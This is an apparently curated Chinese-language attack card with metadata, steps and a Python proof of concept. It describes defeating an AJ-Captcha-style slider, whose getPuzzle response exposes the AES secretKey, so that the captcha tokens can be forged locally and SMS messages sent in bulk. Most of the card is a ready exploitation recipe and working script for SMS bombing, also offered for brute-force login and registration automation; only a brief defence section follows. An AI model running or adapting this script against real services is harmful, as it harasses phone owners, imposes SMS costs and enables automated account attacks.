---
id: web-generic-auth-aj-captcha-blockpuzzle-secretkey-automation-bypass-sms-bomb
title: AJ-Captcha 滑块 blockPuzzle 自动化绕过：getPuzzle 下发 secretKey 加密 pointJson 与 captchaVerification，打码平台解滑块后批量发送短信
type: scenario
domain: web
path: web/generic/auth
technique: aj-captcha-blockpuzzle-secretkey-client-side-automation-sms-bomb
aliases:
- 滑块验证码绕过
- blockPuzzle 滑块
- getPuzzle/checkPuzzle
- captchaVerification 构造
- secretKey 客户端加密
- 打码平台滑块识别
- 滑块绕过短信轰炸
tags:
- web
- auth
- captcha
- slider-captcha
- aj-captcha
- sms
- rate-limit
- automation
- business-logic
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V715
  verified_at: '2026-11-14T01:41:09+08:00'
  notes: 已对照原文与 12 张截图核对：img05/img09 的 pointJson=s(JSON.stringify({x:r,y:5}),secretKey)、img07/img09 的 captchaVerification=s(backToken+'---'+明文,secretKey) 且 AES 模式 ECB、填充 Pkcs7，img10 secretKey=e.repData.secretKey，img11 exp 的 two_str/three_str 与 encode(secretKey,...) 及 img12 循环成功输出均与卡片一致；img03 前端倒计时 52S 支持「仅前端 60s 限制」判断。卡片以「AJ-Captcha 风格」标注，原文未点名框架但协议特征（blockPuzzle/getPuzzle/checkPuzzle/secretKey/repData/captchaVerification）吻合。未验证点：未复跑 exp、未连接打码平台；原文未标应用/版本，未设 affected_versions。
---

## 一句话结论

登录短信接口前的滑块验证采用 AJ-Captcha 风格 `blockPuzzle`：`/getPuzzle` 把 `secretKey`、拼图图片和 `token` 一起返回客户端，`/checkPuzzle` 的 `pointJson` 与发短信的 `captchaVerification` 都只是用该 `secretKey` 做的 AES-ECB/PKCS7 加密；攻击者用打码平台识别拼图缺口的 x 坐标后，本地按同样算法构造两个加密值即可自动通过滑块，再因后端短信发送没有 60 秒间隔限制而批量发送验证码短信。

## 原理

- **三步流程**：`/getPuzzle` → `/checkPuzzle` → `/sendMobileValidCode`。第一个请求 `{"captchaType":"blockPuzzle"}` 的响应 `repData` 含 `secretKey`、`originalImageBase64`（背景图）、`jigsawImageBase64`（滑块图）、`token`（backToken）。
- **pointJson 的构造**：JS 中 `pointJson = AES(JSON.stringify({x: r, y: 5}), secretKey)`，加密模式 ECB、填充 Pkcs7，`r` 是滑块移动距离（缺口 x 坐标）；删除/伪造该值后端会报验证码过期或校验失败。
- **captchaVerification 的构造**：JS 先对传入值解密，再用 `secretKey` 加密 `backToken + "---" + 明文 point JSON`；Python 复现为 `token + "---" + two_str` 后同样 AES-ECB-PKCS7 加密。也就是说发短信所需的「验证凭证」完全可由客户端用 getPuzzle 下发的密钥构造。
- **为什么滑块不是安全边界**：密钥 `secretKey`、一次性 token、明文结构与加密算法全部在客户端可见；服务端只验证密文能否用 token 对应的 secretKey 解出合法坐标，不校验真实拖动轨迹/行为，也不绑定操作人。拼图缺口可用打码平台的滑块识别接口或本地图像匹配得到（平台返回左上/右下两点，取左上角 x 即可）。
- **为什么能批量发短信**：同一账号开两个页面先后点「获取验证码」，60 秒内的第二次请求仍成功，说明倒计时只在前端，后端没有按手机号/IP/会话的时间窗或次数限制。于是每次 getPuzzle→识别→checkPuzzle→send 循环就能对任意手机号发一条短信；原文脚本循环输出「绕过滑块并爆破验证码成功」。
- **危害**：对任意手机号实施短信轰炸（骚扰与短信费用损失），也可为该接口支持的撞库、注册、找回密码等自动化流程清障。原文将短信炸弹视为高危漏洞。
- **边界**：若后端把 captcha token 与手机号/会话绑定、一次性使用、限制每日发送次数，或校验拖动轨迹与耗时，则单纯复刻加密不够；需要结合会话保持、重放或换 key 策略。

## 触发条件

- 目标使用 AJ-Captcha `blockPuzzle` 滑块，`getPuzzle` 响应下发 `secretKey`、`token` 与图片；
- 短信发送接口要求 `captchaVerification`，其构造只依赖 getPuzzle 的 `secretKey`/`token`；
- 短信接口后端没有手机号/IP/会话级发送间隔或日次数限制（或限制可绕过）；
- 能调用打码平台/本地识别获取拼图缺口 x 坐标；
- 接口可达（登录页即可）。

## 利用步骤

1. **取凭证**：`POST /getPuzzle`，body `{"captchaType":"blockPuzzle"}`，取 `repData.secretKey`、`repData.token`、`repData.originalImageBase64`、`repData.jigsawImageBase64`。
2. **识别缺口**：把背景图与滑块图提交打码平台（或本地模板匹配），得到缺口左上角 x 坐标 `r`。
3. **过滑块**：构造 `two_str = '{"x":"<r>","y":5}'`，`pointJson = AES-ECB-PKCS7(secretKey, two_str)`（Base64），`POST /checkPuzzle` body `{"captchaType":"blockPuzzle","pointJson":...,"token":token}`。
4. **构造发短信凭证**：`three_str = token + "---" + two_str`，`captchaVerification = AES-ECB-PKCS7(secretKey, three_str)`。
5. **发送**：`POST /sendMobileValidCode` body `{"mobile":"<目标号码>","captchaVerification":...}`；循环 1–5 即可批量发送。
6. **验证限频**：先测同一号码 60 秒内二次发送是否成功（前端倒计时 vs 后端限制）；若有日限额，先确认额度再决定是否继续。

## PoC

```python
import base64, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE = "http://target"
def encode(key: str, s: str) -> str:
    return base64.b64encode(
        AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(s.encode(), 16))
    ).decode()

one = requests.post(BASE + "/getPuzzle", json={"captchaType": "blockPuzzle"}).json()["repData"]
secret, token = one["secretKey"], one["token"]

r = solve_jigsaw(one["originalImageBase64"], one["jigsawImageBase64"])  # 打码平台/模板匹配返回缺口 x
two_str = '{"x":"%s","y":5}' % r
two = requests.post(BASE + "/checkPuzzle", json={
    "captchaType": "blockPuzzle",
    "pointJson": encode(secret, two_str),
    "token": token,
}).json()

three_str = token + "---" + two_str
three = requests.post(BASE + "/sendMobileValidCode", json={
    "mobile": "13xxxxxxxxx",
    "captchaVerification": encode(secret, three_str),
})
print(three.json())
```

说明：`solve_jigsaw` 用打码平台或本地缺口识别实现，原文未给出其代码；secretKey 按 UTF-8 字符串直接作为 AES 密钥（示例为 16 字节），若目标密钥长度/模式不同需按 JS 调整。

## 变体与关联

- **变体（其他 AJ-Captcha 类型）**：`clickWord`/文字点选等同样由 getPuzzle 下发 secretKey 与图片，只是坐标结构不同；复用「客户端持钥加密」这一弱点。
- **变体（绑定更紧）**：若 captcha token 与手机号/会话绑定，需要保持 Cookie 并按同一会话流水线执行；若 token 一次性，需每次重新 getPuzzle。
- **变体（验证码之外）**：同一绕过可用于登录爆破、注册自动化、找回密码等任何受滑块保护的接口。
- **关联**：[[web-generic-auth-sms-bombing-rate-limit-bypass]]（短信接口频控绕过手法合集，本卡在其前端加滑块时的自动化绕过）、[[web-generic-auth-sms-captcha-type-param-validcode-removal-bypass]]（用 type 参数关闭验证码校验的另一类绕过）、[[web-generic-auth-captcha-ocr-username-enum-bruteforce]]（图形验证码 OCR 自动化）、[[web-generic-race-condition-sms-rate-limit-concurrency-bypass]]（并发绕过短信限频）。

## 检测与防御

- **验证码侧**：不要把可复用的密钥/明文结构完全交给客户端决定校验结果；服务端应把 captcha token 与手机号、会话、业务动作绑定，一次性使用并短时过期；校验滑块轨迹、耗时与设备指纹，拒绝机器识别特征；对 getPuzzle 与 checkPuzzle 做频率限制。
- **短信侧**：后端独立实施按手机号、IP、账号、设备的发送间隔与日次数上限；不要只依赖前端倒计时或验证码；对同一号码的批量请求、同一 IP 的高频 getPuzzle/checkPuzzle 告警。
- **检测**：同一 IP/UA 短时间内大量 getPuzzle/checkPuzzle；checkPuzzle 的 x 坐标与图片缺口完全一致且耗时极短；同一 captcha token 被重复使用；短信发送量与失败率异常；响应中「发送成功」频率远超正常用户。
